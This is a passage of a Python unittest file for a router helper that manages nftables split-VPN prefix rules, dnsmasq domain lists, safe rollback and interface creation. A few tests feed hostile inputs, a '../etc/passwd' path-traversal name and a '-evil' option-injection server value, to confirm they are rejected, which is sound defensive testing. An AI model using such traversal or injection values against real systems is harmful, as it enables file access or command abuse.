        marks = sorted(rule['text'] for rule in once)
        self.assertTrue(any('0x100' in mark for mark in marks))
        self.assertTrue(any('0x200' in mark for mark in marks))

        self.run_helper('ctl-tick')
        self.run_helper('ctl-tick')
        again = rules()
        self.assertEqual(len(again), 2)
        self.assertEqual(sorted(rule['handle'] for rule in again), handles)

    def test_prefix_lock_prevents_race_recovers_stale_and_firewall_rollback_restores_immediately(self):
        self.env['PILOT_PREFIX_NFT'] = '1'
        self.run_helper('zone-put', 'telegram', 'vpn', stdin='203.0.113.0/24\n#pilot-end 1\n')
        self.run_helper('zone-put', 'directs', 'direct', stdin='198.51.100.0/24\n#pilot-end 1\n')

        state_path = self.root / 'nft_prefix_state.json'
        def wipe_chain():
            st = json.loads(state_path.read_text())
            st['chains'].pop('pilot_prefix', None)
            state_path.write_text(json.dumps(st))

        # 1) Active fresh lock causes periodic probe to skip without racing.
        now_ts = int(subprocess.run(['date', '+%s'], capture_output=True, text=True, env=self.env, check=True).stdout.strip())
        wipe_chain()
        lock_dir = self.root / 'pilot-prefix.lock'
        lock_dir.mkdir()
        (lock_dir / 'pid').write_text('999999\n')
        (lock_dir / 'ts').write_text(f'{now_ts}\n')
        self.run_helper('probe')
        st_locked = json.loads(state_path.read_text())
        self.assertNotIn('pilot_prefix', st_locked.get('chains', {}),
                         'probe must not mutate pilot_prefix while lock is actively held')
        self.assertTrue(lock_dir.exists(), 'fresh lock must not be removed by non-owner')

        # 2) Stale lock (> 30s) is recovered and prefix rules are restored cleanly.
        (lock_dir / 'ts').write_text(f'{now_ts - 120}\n')
        self.run_helper('probe')
        self.assertFalse(lock_dir.exists(), 'stale lock must be released after recovery')
        restored = json.loads(state_path.read_text())['chains']['pilot_prefix']['rules']
        self.assertEqual(len(restored), 2)

        # 3) Firewall safe-rollback restores pilot_prefix immediately (no wait for cron).
        fw_cfg = self.root / 'config' / 'firewall'
        fw_cfg.parent.mkdir(parents=True, exist_ok=True)
        fw_cfg.write_text("config defaults\n\toption input 'ACCEPT'\n")
        self.run_helper('safe-arm', '60', 'firewall', stdin='FW edit\n')
        fw_cfg.write_text("config defaults\n\toption input 'REJECT'\n")
        wipe_chain()
        self.run_helper('safe-rollback')
        after_rb = json.loads(state_path.read_text())['chains'].get('pilot_prefix', {}).get('rules', [])
        self.assertEqual(len(after_rb), 2, 'safe-rollback of firewall must immediately restore pilot_prefix rules')
        self.assertFalse(lock_dir.exists())

    def test_prefix_restore_single_nft_list_exact_token_and_direct_missing_set_resilience(self):
        self.env['PILOT_PREFIX_NFT'] = '1'
        r_a = self.run_helper('zone-put', 'svc_a', 'vpn', stdin='203.0.113.0/24\n#pilot-end 1\n')
        r_b = self.run_helper('zone-put', 'svc_b', 'direct', stdin='198.51.100.0/24\n#pilot-end 1\n')
        r_c = self.run_helper('zone-put', 'svc_c', 'direct', stdin='192.0.2.0/24\n#pilot-end 1\n')
        self.assertIn('ok ', r_a.stdout)
        self.assertIn('ok ', r_b.stdout)
        self.assertIn('ok ', r_c.stdout)

        def parse_set(out):
            for tok in out.split():
                if tok.startswith('set='):
                    return tok.split('=', 1)[1]
            self.fail(f'missing set= in {out!r}')

        set_b = parse_set(r_b.stdout)
        set_c = parse_set(r_c.stdout)

        # 1) When all 3 rules are already present, probe calls `nft list chain inet fw4 pilot_prefix` ONCE.
        log_path = self.root / 'commands.jsonl'
        before_lines = len(log_path.read_text().splitlines()) if log_path.exists() else 0
        self.run_helper('probe')
        entries = [json.loads(line) for line in log_path.read_text().splitlines()[before_lines:] if line.strip()]
        chain_lists = [
            e for e in entries
            if isinstance(e, list) and len(e) == 2 and e[0] == 'nft' and e[1][:5] == ['list', 'chain', 'inet', 'fw4', 'pilot_prefix']
        ]
        self.assertEqual(len(chain_lists), 1, f'expected exactly 1 chain list for 3 sets, got {len(chain_lists)}')
        add_rules = [e for e in entries if isinstance(e, list) and len(e) == 2 and e[0] == 'nft' and e[1][:2] == ['add', 'rule']]
        self.assertEqual(add_rules, [], 'healthy rules must not trigger nft add rule')

        # 2) Exact @<set> token check: a rule referencing @<set_b>_extra must NOT mask missing @<set_b>.
        state_path = self.root / 'nft_prefix_state.json'
        st = json.loads(state_path.read_text())
        st['chains']['pilot_prefix']['rules'] = [
            r for r in st['chains']['pilot_prefix']['rules'] if f'@{set_b}' not in r['text'].split()
        ]
        st['chains']['pilot_prefix']['rules'].append({
            'handle': 999,
            'text': f'iifname "br-lan" ip daddr @{set_b}_extra meta mark set 0x200',
        })
        state_path.write_text(json.dumps(st))
        self.run_helper('probe')
        st_after = json.loads(state_path.read_text())
        exact_b = [r for r in st_after['chains']['pilot_prefix']['rules'] if f'@{set_b}' in r['text'].split()]
        self.assertEqual(len(exact_b), 1, 'prefix-overlapping set name must not prevent restoring exact @set rule')

        # 3) Missing direct set in kernel must be skipped so remaining direct sets still move after vpn sets.
        st = json.loads(state_path.read_text())
        st['sets'].pop(set_b, None)
        state_path.write_text(json.dumps(st))
        r_d = self.run_helper('zone-put', 'svc_d', 'vpn', stdin='203.0.113.128/25\n#pilot-end 1\n')
        self.assertIn('ok ', r_d.stdout)
        set_d = parse_set(r_d.stdout)
        rules_now = json.loads(state_path.read_text())['chains']['pilot_prefix']['rules']
        idx_d = next(i for i, r in enumerate(rules_now) if f'@{set_d}' in r['text'].split())
        idx_c = next(i for i, r in enumerate(rules_now) if f'@{set_c}' in r['text'].split())
        self.assertGreater(idx_c, idx_d, 'surviving direct rule must still be moved after vpn rules')

    def test_zone_put_keeps_the_old_file_when_the_upload_is_cut(self):
        self.run_helper('zone-put', 'blocks.zone', 'direct', stdin='203.0.113.0/24\n#pilot-end 1\n')
        rejected = self.run_helper(
            'zone-put', 'blocks.zone', 'direct',
            stdin='198.51.100.0/25\n203.0.113.5/32\n',
            ok=False,
        )
        self.assertIn('incomplete list', rejected.stderr)
        stored = self.router / 'prefix-files' / 'blocks.zone'
        self.assertEqual(stored.read_text().splitlines(), ['203.0.113.0/24'])

    def test_safe_rollback_removes_a_list_added_after_arm(self):
        self.run_helper('zone-put', 'keep.zone', 'direct', stdin='203.0.113.0/24\n#pilot-end 1\n')
        self.run_helper('name-put', 'keep-names', 'direct', stdin='keep.example\n#pilot-end 1\n')
        self.run_helper('safe-arm', '60', 'rules', stdin='Add a list\n')
        self.run_helper('zone-put', 'extra.zone', 'vpn', stdin='198.51.100.0/25\n#pilot-end 1\n')
        self.run_helper('name-put', 'extra-names', 'vpn', stdin='extra.example\n#pilot-end 1\n')
        self.assertTrue((self.router / 'prefix-files' / 'extra.zone').is_file())
        self.assertTrue((self.root / 'dnsmasq.d' / 'pilot-name-extra-names.conf').is_file())
        self.run_helper('safe-rollback')
        self.assertTrue((self.router / 'prefix-files' / 'keep.zone').is_file())
        self.assertTrue((self.router / 'name-files' / 'keep-names').is_file())
        self.assertTrue((self.root / 'dnsmasq.d' / 'pilot-name-keep-names.conf').is_file())
        self.assertFalse((self.router / 'prefix-files' / 'extra.zone').exists())
        self.assertFalse((self.router / 'prefix-files' / 'extra.zone.meta').exists())
        self.assertFalse((self.router / 'name-files' / 'extra-names').exists())
        self.assertFalse((self.root / 'dnsmasq.d' / 'pilot-name-extra-names.conf').exists())
        rejected = self.run_helper('zone-put', '../etc/passwd', 'direct', stdin='203.0.113.0/24\n', ok=False)
        self.assertIn('bad name', rejected.stderr)

    def test_padded_direct_mark_keeps_prefix_file_on_direct_list(self):
        (self.router / 'ru.zone').write_text('2.56.24.0/22\n2.57.0.0/24\n')
        (self.root / 'nft_fw4.txt').write_text(
            'table inet fw4 {\n'
            '\tchain vpnsplit_mark {\n'
            '\t\tiifname "br-lan" ip daddr @ru4 meta mark set 0x00000200\n'
            '\t}\n'
            '}\n'
        )
        (self.root / 'nft_elements.txt').write_text('ru4 2.56.24.0/22\n')
        out = self.run_helper('domains').stdout
        self.assertIn('zone_file:ru.zone|direct|2|1', out)

        (self.root / 'nft_fw4.txt').write_text(
            'table inet fw4 {\n'
            '\tchain other {\n'
            '\t\tiifname "br-lan" ip daddr @ru4 meta mark set 0x00000100\n'
            '\t}\n'
            '}\n'
        )
        moved = self.run_helper('domains').stdout
        self.assertIn('zone_file:ru.zone|vpn|2|1', moved)

    def test_name_put_reports_a_file_without_expanding_names(self):
        created = self.run_helper(
            'name-put', 'svc-telegram', 'vpn',
            stdin='telegram.org\n# skip\ncdn-telegram.org\n#pilot-end 2\n'
        )
        self.assertIn('ok ', created.stdout)
        stored = self.router / 'name-files' / 'svc-telegram'
        self.assertEqual(stored.read_text().splitlines(), ['telegram.org', 'cdn-telegram.org'])
        meta = (self.router / 'name-files' / 'svc-telegram.meta').read_text()
        self.assertIn('target=vpn', meta)
        conf = (self.root / 'dnsmasq.d' / 'pilot-name-svc-telegram.conf').read_text()
        self.assertIn('nftset=/telegram.org/cdn-telegram.org/inet#fw4#vpn4', conf)
        lines = self.run_helper('name-lines', 'svc-telegram').stdout.splitlines()
        self.assertEqual(lines, ['telegram.org', 'cdn-telegram.org'])
        listed = self.run_helper('domains').stdout
        self.assertIn('name_file:svc-telegram|vpn|2|1', listed)
        self.assertNotIn('vpn:telegram.org', listed)
        removed = self.run_helper('name-del', 'svc-telegram')
        self.assertIn('ok ', removed.stdout)
        self.assertFalse(stored.exists())
        self.assertFalse((self.root / 'dnsmasq.d' / 'pilot-name-svc-telegram.conf').exists())
        rejected = self.run_helper('name-put', '../etc/passwd', 'direct', stdin='example.org\n', ok=False)
        self.assertIn('bad name', rejected.stderr)

    def test_name_put_creates_confdir_on_demand_and_other_commands_do_not(self):
        import shutil
        dnsmasq_dir = self.root / 'dnsmasq.d'
        shutil.rmtree(dnsmasq_dir)
        self.assertFalse(dnsmasq_dir.exists())

        for cmd in (('status',), ('domains',), ('caps',), ('pkg-status',)):
            self.run_helper(*cmd)
            self.assertFalse(dnsmasq_dir.exists(), f'{cmd} must not create dnsmasq.d')
            uci_state = json.loads((self.root / 'uci.json').read_text())
            self.assertNotIn('dhcp.@dnsmasq[0].confdir', uci_state, f'{cmd} must not set confdir')

        first = self.run_helper(
            'name-put', 'svc-first', 'vpn',
            stdin='example.org\n#pilot-end 1\n'
        )
        self.assertIn('ok ', first.stdout)
        self.assertTrue(dnsmasq_dir.is_dir())
        uci_state = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_state.get('dhcp.@dnsmasq[0].confdir'), str(dnsmasq_dir))
        self.assertTrue((dnsmasq_dir / 'pilot-name-svc-first.conf').is_file())

        # Second name-put is idempotent and keeps the same confdir.
        second = self.run_helper(
            'name-put', 'svc-second', 'direct',
            stdin='direct.example\n#pilot-end 1\n'
        )
        self.assertIn('ok ', second.stdout)
        uci_state = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_state.get('dhcp.@dnsmasq[0].confdir'), str(dnsmasq_dir))
        self.assertTrue((dnsmasq_dir / 'pilot-name-svc-second.conf').is_file())

        # Deleting all lists removes the conf files but keeps dnsmasq.d and confdir.
        self.run_helper('name-del', 'svc-first')
        self.run_helper('name-del', 'svc-second')
        self.assertFalse((dnsmasq_dir / 'pilot-name-svc-first.conf').exists())
        self.assertFalse((dnsmasq_dir / 'pilot-name-svc-second.conf').exists())
        self.assertTrue(dnsmasq_dir.is_dir())
        uci_state = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(uci_state.get('dhcp.@dnsmasq[0].confdir'), str(dnsmasq_dir))

    def test_name_put_preserves_custom_confdir(self):
        import shutil
        default_dir = self.root / 'dnsmasq.d'
        shutil.rmtree(default_dir)
        custom_dir = self.root / 'custom-dnsmasq.d'
        uci_path = self.root / 'uci.json'
        uci_path.write_text(json.dumps({'dhcp.@dnsmasq[0].confdir': str(custom_dir)}))

        created = self.run_helper(
            'name-put', 'svc-custom', 'vpn',
            stdin='custom.example\n#pilot-end 1\n'
        )
        self.assertIn('ok ', created.stdout)
        self.assertFalse(default_dir.exists())
        self.assertTrue((custom_dir / 'pilot-name-svc-custom.conf').is_file())
        uci_state = json.loads(uci_path.read_text())
        self.assertEqual(uci_state.get('dhcp.@dnsmasq[0].confdir'), str(custom_dir))

        listed = self.run_helper('domains').stdout
        self.assertIn('name_file:svc-custom|vpn|1|1', listed)

        self.run_helper('name-del', 'svc-custom')
        self.assertFalse((custom_dir / 'pilot-name-svc-custom.conf').exists())
        self.assertTrue(custom_dir.is_dir())
        uci_state = json.loads(uci_path.read_text())
        self.assertEqual(uci_state.get('dhcp.@dnsmasq[0].confdir'), str(custom_dir))

    def test_name_put_rejects_dnsmasq_without_nftset_and_leaves_confdir_untouched(self):
        import shutil
        dnsmasq_dir = self.root / 'dnsmasq.d'
        shutil.rmtree(dnsmasq_dir)
        self.env['DNSMASQ_NO_NFTSET'] = '1'

        rejected = self.run_helper(
            'name-put', 'svc-nonft', 'vpn',
            stdin='example.org\n#pilot-end 1\n',
            ok=False
        )
        self.assertIn('nftset', rejected.stderr.lower())
        self.assertIn('dnsmasq-full', rejected.stderr.lower())
        self.assertFalse(dnsmasq_dir.exists())
        uci_state = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('dhcp.@dnsmasq[0].confdir', uci_state)

    def test_name_put_rolls_back_newly_set_confdir_on_dnsmasq_test_failure(self):
        import shutil
        dnsmasq_dir = self.root / 'dnsmasq.d'
        shutil.rmtree(dnsmasq_dir)
        self.env['DNSMASQ_TEST_FAIL'] = '1'

        failed = self.run_helper(
            'name-put', 'svc-fail', 'vpn',
            stdin='example.org\n#pilot-end 1\n',
            ok=False
        )
        self.assertIn('dnsmasq rejected', failed.stderr)
        self.assertFalse(dnsmasq_dir.exists())
        uci_state = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('dhcp.@dnsmasq[0].confdir', uci_state)

    def test_set_domains_creates_confdir_on_demand_and_preserves_custom_confdir(self):
        import shutil
        dnsmasq_dir = self.root / 'dnsmasq.d'
        shutil.rmtree(dnsmasq_dir)
        uci_path = self.root / 'uci.json'

        ok = self.run_helper('set-domains', stdin='direct=example.com\nvpn=blocked.example\n')
        self.assertIn('ok', ok.stdout)
        self.assertTrue((dnsmasq_dir / 'user-direct.conf').is_file())
        self.assertTrue((dnsmasq_dir / 'user-vpn.conf').is_file())
        self.assertEqual(json.loads(uci_path.read_text()).get('dhcp.@dnsmasq[0].confdir'), str(dnsmasq_dir))

        shutil.rmtree(dnsmasq_dir)
        custom_dir = self.root / 'custom-dnsmasq.d'
        uci_path.write_text(json.dumps({'dhcp.@dnsmasq[0].confdir': str(custom_dir)}))

        ok_custom = self.run_helper('set-domains', stdin='direct=custom.example\n')
        self.assertIn('ok', ok_custom.stdout)
        self.assertFalse(dnsmasq_dir.exists())
        self.assertTrue((custom_dir / 'user-direct.conf').is_file())
        self.assertEqual(json.loads(uci_path.read_text()).get('dhcp.@dnsmasq[0].confdir'), str(custom_dir))
        listed = self.run_helper('domains').stdout
        self.assertIn('direct:custom.example\n', listed)

    def test_set_domains_rejects_dnsmasq_without_nftset_and_rolls_back_confdir_on_failure(self):
        import shutil
        dnsmasq_dir = self.root / 'dnsmasq.d'
        shutil.rmtree(dnsmasq_dir)
        self.env['DNSMASQ_NO_NFTSET'] = '1'
        rejected = self.run_helper('set-domains', stdin='direct=example.org\n', ok=False)
        self.assertIn('nftset', rejected.stderr.lower())
        self.assertIn('dnsmasq-full', rejected.stderr.lower())
        self.assertFalse(dnsmasq_dir.exists())
        self.assertNotIn('dhcp.@dnsmasq[0].confdir', json.loads((self.root / 'uci.json').read_text()))

        del self.env['DNSMASQ_NO_NFTSET']
        self.env['DNSMASQ_TEST_FAIL'] = '1'
        failed = self.run_helper('set-domains', stdin='vpn=example.org\n', ok=False)
        self.assertIn('dnsmasq config check failed', failed.stderr)
        self.assertFalse(dnsmasq_dir.exists())
        self.assertNotIn('dhcp.@dnsmasq[0].confdir', json.loads((self.root / 'uci.json').read_text()))

    def test_pkg_status_and_add_stay_on_the_allowlist(self):
        opkg = self.bin / 'opkg'
        opkg.write_text(
            '#!/usr/bin/env python3\n'
            'import os, sys\n'
            'args = sys.argv[1:]\n'
            'root = os.environ["FIXTURE_ROOT"]\n'
            'if args[:1] == ["status"] and len(args) > 1 and args[1] == "amneziawg-tools":\n'
            '    print("Status: install ok installed")\n'
            '    print("Version: 1.0.4")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["status"]:\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["update"]:\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["install"]:\n'
            '    open(os.path.join(root, "installed.txt"), "a").write(" ".join(args[1:]) + "\\n")\n'
            '    sys.exit(0)\n'
            'sys.exit(1)\n'
        )
        opkg.chmod(0o755)
        status = self.run_helper('pkg-status').stdout
        self.assertIn('manager=opkg', status)
        self.assertIn('pkg:amneziawg-tools|1|1.0.4', status)
        self.assertIn('pkg:kmod-amneziawg|0|-', status)
        self.assertIn('pkg:xray-core|0|-', status)
        self.assertIn('pkg:adblock-fast|0|-', status)
        self.assertIn('pkg:banip|0|-', status)
        self.assertIn('pkg:https-dns-proxy|0|-', status)
        refused = self.run_helper('pkg-add', 'busybox', ok=False)
        self.assertIn('package not allowed', refused.stderr)
        self.assertFalse((self.root / 'installed.txt').exists())
        added = self.run_helper('pkg-add', 'kmod-amneziawg', 'amneziawg-tools')
        self.assertIn('ok ', added.stdout)
        self.assertEqual((self.root / 'installed.txt').read_text().strip(), 'kmod-amneziawg amneziawg-tools')

    def test_set_domains_routes_ipv4_and_cidr_in_nft_and_roundtrips(self):
        (self.router / 'dns.conf').write_text('RU_DNS="192.168.1.1"\nGLOBAL_DNS="10.2.0.1"\n')
        res_set = self.run_helper(
            'set-domains',
            stdin='direct=yandex.ru\ndirect=203.0.113.10\ndirect=198.51.100.0/24\nvpn=netflix.com\nvpn=192.0.2.0/24\n'
        )
        self.assertIn('ok', res_set.stdout)

        direct_dns = (self.root / 'dnsmasq.d' / 'user-direct.conf').read_text()
        vpn_dns = (self.root / 'dnsmasq.d' / 'user-vpn.conf').read_text()
        self.assertIn('yandex.ru', direct_dns)
        self.assertNotIn('203.0.113.10', direct_dns)
        self.assertNotIn('198.51.100.0/24', direct_dns)
        self.assertIn('netflix.com', vpn_dns)
        self.assertNotIn('192.0.2.0/24', vpn_dns)

        self.assertEqual((self.router / 'user-direct-ips').read_text().splitlines(), ['203.0.113.10', '198.51.100.0/24'])
        self.assertEqual((self.router / 'user-vpn-ips').read_text().splitlines(), ['192.0.2.0/24'])

        nft_cmds = self.logged_commands('nft')
        self.assertTrue(any('direct4' in args and '203.0.113.10,198.51.100.0/24' in ' '.join(args) for args in nft_cmds), nft_cmds)
        self.assertTrue(any('vpn4' in args and '192.0.2.0/24' in ' '.join(args) for args in nft_cmds), nft_cmds)

        res_get = self.run_helper('domains').stdout.splitlines()
        self.assertIn('direct:yandex.ru', res_get)
        self.assertIn('direct:203.0.113.10', res_get)
        self.assertIn('direct:198.51.100.0/24', res_get)
        self.assertIn('vpn:netflix.com', res_get)
        self.assertIn('vpn:192.0.2.0/24', res_get)

    def test_set_domains_manages_builtin_exceptions_when_requested_and_preserves_legacy_callers(self):
        (self.router / 'dns.conf').write_text('RU_DNS="192.168.1.1"\nGLOBAL_DNS="10.2.0.1"\n')
        psn = self.root / 'dnsmasq.d' / 'direct-psn.conf'
        psn.write_text('server=/psn.net/192.168.1.1\nnftset=/psn.net/inet#fw4#direct4\n')

        # Without builtin_managed=1, direct-psn.conf stays untouched.
        res_legacy = self.run_helper('set-domains', stdin='direct=yandex.ru\n')
        self.assertIn('ok', res_legacy.stdout)
        self.assertIn('psn.net', psn.read_text())

        # With builtin_managed=1, builtin rules update direct-psn.conf and builtin-direct-ips.
        res_managed = self.run_helper(
            'set-domains',
            stdin='direct=yandex.ru\nbuiltin_managed=1\nbuiltin=custom.ru\nbuiltin=198.51.100.0/24\nbuiltin=bad/entry/99\n'
        )
        self.assertIn('ok', res_managed.stdout)
        psn_text = psn.read_text()
        self.assertIn('custom.ru', psn_text)
        self.assertNotIn('psn.net', psn_text)
        self.assertNotIn('198.51.100.0/24', psn_text)
        self.assertEqual((self.router / 'builtin-direct-ips').read_text().splitlines(), ['198.51.100.0/24'])

        listed = self.run_helper('domains').stdout.splitlines()
        self.assertIn('builtin:custom.ru', listed)
        self.assertIn('builtin:198.51.100.0/24', listed)
        self.assertNotIn('builtin:psn.net', listed)

        # Clearing builtin rules empties direct-psn.conf and builtin-direct-ips.
        self.run_helper('set-domains', stdin='builtin_managed=1\n')
        listed_after = self.run_helper('domains').stdout.splitlines()
        self.assertFalse(any(line.startswith('builtin:') for line in listed_after))

    def test_wifi_air_validation_and_reporting(self):
        res_bad = self.run_helper('wifi-air', '15', ok=False)
        self.assertIn('seconds must be 1..10', res_bad.stderr)

        (self.root / 'uci.json').write_text(json.dumps({
            'wireless.radio0': 'wifi-device',
            'wireless.radio0.band': '5g',
        }))
        res = self.run_helper('wifi-air', '1')
        self.assertIn('radio=0|', res.stdout)
        self.assertIn('bss=0|', res.stdout)

    def test_safe_rollback_clears_tuns_cache_and_iface_file(self):
        cfg_file = self.root / 'config' / 'network'
        cfg_file.write_text('config interface "wan"\n')
        tuns_cache = self.root / 'pilot-tuns.cache'
        tuns_cache.write_text('1700000000|fp1|awg0\n')
        iface_file = self.root / 'pilot-ifaces'
        iface_file.write_text('router=192.168.1.1\tport=wan\tproto=dhcp\n')

        self.run_helper('safe-arm', '60', 'network', stdin='Rollback cache cleanup\n')
        cfg_file.write_text('config interface "wan"\n\toption proto "static"\n')
        self.run_helper('safe-rollback')

        self.assertFalse(tuns_cache.exists(), '/tmp/pilot-tuns.cache must be removed on safe-rollback')
        self.assertFalse(iface_file.exists(), '/tmp/pilot-ifaces must be removed on safe-rollback')

    def test_iface_create_options_and_impossible_combinations(self):
        proto_dir = self.root / 'proto'
        proto_dir.mkdir()
        for p in ('dhcp', 'dhcpv6', 'pppoe', 'amneziawg', 'wireguard'):
            (proto_dir / f'{p}.sh').write_text('#!/bin/sh\n')
        self.env['PILOT_NETIFD_PROTO_DIR'] = str(proto_dir)

        for d in ('eth0', 'br-lan', 'awg0', 'lo'):
            (self.root / 'sys-net' / d).mkdir(parents=True, exist_ok=True)

        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.device': 'br-lan',
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth0',
            'firewall.z0': 'zone',
            'firewall.z0.name': 'lan',
            'firewall.z1': 'zone',
            'firewall.z1.name': 'wan',
        }))

        opts = json.loads(self.run_helper('iface-create-options').stdout)
        for p in ('static', 'none', 'dhcp', 'dhcpv6', 'pppoe', 'amneziawg', 'wireguard'):
            self.assertIn(p, opts['protocols'])
        self.assertEqual(opts['zones'], ['lan', 'wan'])

        devs = {d['name']: d for d in opts['devices']}
        self.assertNotIn('lo', devs)
        self.assertEqual(devs['eth0']['kind'], 'ethernet')
        self.assertEqual(devs['eth0']['usedBy'], ['wan'])
        self.assertEqual(devs['br-lan']['kind'], 'bridge')
        self.assertEqual(devs['awg0']['kind'], 'vpn')
        self.assertEqual(devs['@wan']['kind'], 'alias')
        self.assertEqual(devs['@lan']['kind'], 'alias')

    def test_iface_create_options_ppp_plugins_and_l2tp(self):
        proto_dir = self.root / 'proto_ppp'
        proto_dir.mkdir()
        pppd_dir = self.root / 'pppd_plugins'
        pppd_ver = pppd_dir / '2.5.0'
        pppd_ver.mkdir(parents=True)
        self.env['PILOT_NETIFD_PROTO_DIR'] = str(proto_dir)
        self.env['PILOT_PPPD_PLUGIN_DIR'] = str(pppd_dir)

        (proto_dir / 'dhcp.sh').write_text('#!/bin/sh\n')
        (pppd_ver / 'pppoe.so').write_text('')

        # Without ppp.sh, pppoe.so alone must not expose pppoe or ppp
        opts_no_ppp = json.loads(self.run_helper('iface-create-options').stdout)
        self.assertNotIn('ppp', opts_no_ppp['protocols'])
        self.assertNotIn('pppoe', opts_no_ppp['protocols'])
        self.assertNotIn('pptp', opts_no_ppp['protocols'])

        # With ppp.sh and pppoe.so, pppoe is exposed but ppp and pptp are not
        (proto_dir / 'ppp.sh').write_text('#!/bin/sh\n')
        opts_pppoe = json.loads(self.run_helper('iface-create-options').stdout)
        self.assertIn('pppoe', opts_pppoe['protocols'])
        self.assertNotIn('ppp', opts_pppoe['protocols'])
        self.assertNotIn('pptp', opts_pppoe['protocols'])

        # Adding pptp.so and l2tp.sh exposes pptp and l2tp as well, still omitting ppp
        (pppd_ver / 'pptp.so').write_text('')
        (proto_dir / 'l2tp.sh').write_text('#!/bin/sh\n')
        opts_all = json.loads(self.run_helper('iface-create-options').stdout)
        self.assertIn('pppoe', opts_all['protocols'])
        self.assertIn('pptp', opts_all['protocols'])
        self.assertIn('l2tp', opts_all['protocols'])
        self.assertNotIn('ppp', opts_all['protocols'])

    def test_iface_create_options_wifi_ssid_labels_and_bridge_binding(self):
        for d in ('phy0-ap0', 'phy1-ap0', 'br-lan'):
            (self.root / 'sys-net' / d).mkdir(parents=True, exist_ok=True)
        brif = self.root / 'sys-net' / 'br-lan' / 'brif'
        brif.mkdir(parents=True, exist_ok=True)
        (brif / 'phy1-ap0').mkdir(exist_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.device': 'br-lan',
            'wireless.ap0': 'wifi-iface',
            'wireless.ap0.ifname': 'phy0-ap0',
            'wireless.ap0.network': 'lan',
            'wireless.ap0.mode': 'ap',
            'wireless.ap0.ssid': 'Vision "2.4g"\\Guest',
            'wireless.ap1': 'wifi-iface',
            'wireless.ap1.device': 'radio1',
            'wireless.ap1.network': 'lan',
            'wireless.ap1.mode': 'ap',
            'wireless.ap1.ssid': 'Vision 5g',
        }))
        opts = json.loads(self.run_helper('iface-create-options').stdout)
        devs = {d['name']: d for d in opts['devices']}
        self.assertEqual(devs['phy0-ap0']['kind'], 'wireless')
        self.assertEqual(devs['phy0-ap0']['label'], 'Vision "2.4g"\\Guest')
        self.assertEqual(devs['phy0-ap0']['usedBy'], ['lan'])
        self.assertEqual(devs['phy1-ap0']['kind'], 'wireless')
        self.assertEqual(devs['phy1-ap0']['label'], 'Vision 5g')
        self.assertEqual(devs['phy1-ap0']['usedBy'], ['lan'])

        # Impossible combinations must fail cleanly before touching UCI
        res_reserved = self.run_helper('iface-set', 'loopback', stdin='create=1\nproto=static\n', ok=False)
        self.assertIn('reserved', res_reserved.stderr)

        res_tun_dev = self.run_helper('iface-set', 'awg1', stdin='create=1\nproto=amneziawg\ndevice=eth0\n', ok=False)
        self.assertIn('virtual device', res_tun_dev.stderr)

        res_pppoe_empty = self.run_helper('iface-set', 'isp1', stdin='create=1\nproto=pppoe\nusername=u\n', ok=False)
        self.assertIn('pppoe', res_pppoe_empty.stderr)

        res_pppoe_alias = self.run_helper('iface-set', 'isp1', stdin='create=1\nproto=pppoe\ndevice=@wan\nusername=u\n', ok=False)
        self.assertIn('pppoe', res_pppoe_alias.stderr)

        res_pppoe_tun = self.run_helper('iface-set', 'isp1', stdin='create=1\nproto=pppoe\ndevice=awg0\nusername=u\n', ok=False)
        self.assertIn('pppoe', res_pppoe_tun.stderr)

        res_dhcp_tun = self.run_helper('iface-set', 'bad1', stdin='create=1\nproto=dhcp\ndevice=awg0\n', ok=False)
        self.assertIn('invalid device', res_dhcp_tun.stderr)

        res_static_lo = self.run_helper('iface-set', 'bad2', stdin='create=1\nproto=static\ndevice=lo\nipaddr=192.168.5.1\n', ok=False)
        self.assertIn('invalid device', res_static_lo.stderr)

        # Valid combinations succeed and persist expected UCI keys
        res_ok = self.run_helper(
            'iface-set', 'dmz',
            stdin='create=1\nproto=static\ndevice=eth0.10\nipaddr=192.168.10.1\nnetmask=255.255.255.0\nzone=lan\n'
        )
        self.assertIn('ok', res_ok.stdout)
        res_none = self.run_helper('iface-set', 'portmon', stdin='create=1\nproto=none\ndevice=eth0\n')
        self.assertIn('ok', res_none.stdout)
        res_awg = self.run_helper('iface-set', 'awg1', stdin='create=1\nproto=amneziawg\n')
        self.assertIn('ok', res_awg.stdout)

        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db['network.dmz.proto'], 'static')
        self.assertEqual(db['network.dmz.device'], 'eth0.10')
        self.assertEqual(db['network.portmon.proto'], 'none')
        self.assertEqual(db['network.portmon.device'], 'eth0')
        self.assertEqual(db['network.awg1.proto'], 'amneziawg')

    def test_iface_set_pptp_and_l2tp_validation_and_creation(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'firewall.z0': 'zone',
            'firewall.z0.name': 'wan',
        }))

        # Reject physical device, missing server, bad server, and missing username
        res_dev = self.run_helper(
            'iface-set', 'pptp0',
            stdin='create=1\nproto=pptp\ndevice=eth0\nserver=vpn.example.com\nusername=user1\n',
            ok=False
        )
        self.assertIn('virtual device', res_dev.stderr)

        res_nosrv = self.run_helper(
            'iface-set', 'pptp0',
            stdin='create=1\nproto=pptp\nusername=user1\n',
            ok=False
        )
        self.assertIn('server', res_nosrv.stderr)

        res_badsrv = self.run_helper(
            'iface-set', 'l2tp0',
            stdin='create=1\nproto=l2tp\nserver=-evil\nusername=user1\n',
            ok=False
        )
        self.assertIn('bad server', res_badsrv.stderr)

        res_nouser = self.run_helper(
            'iface-set', 'l2tp0',
            stdin='create=1\nproto=l2tp\nserver=vpn.example.com\n',
            ok=False
        )
        self.assertIn('username', res_nouser.stderr)

        # Missing password on create must fail for PPTP and L2TP
        res_no_pw_pptp = self.run_helper(
            'iface-set', 'pptp0', 'skip-reload',
            stdin='create=1\nproto=pptp\nserver=vpn.example.com\nusername=alice\n',
            ok=False
        )
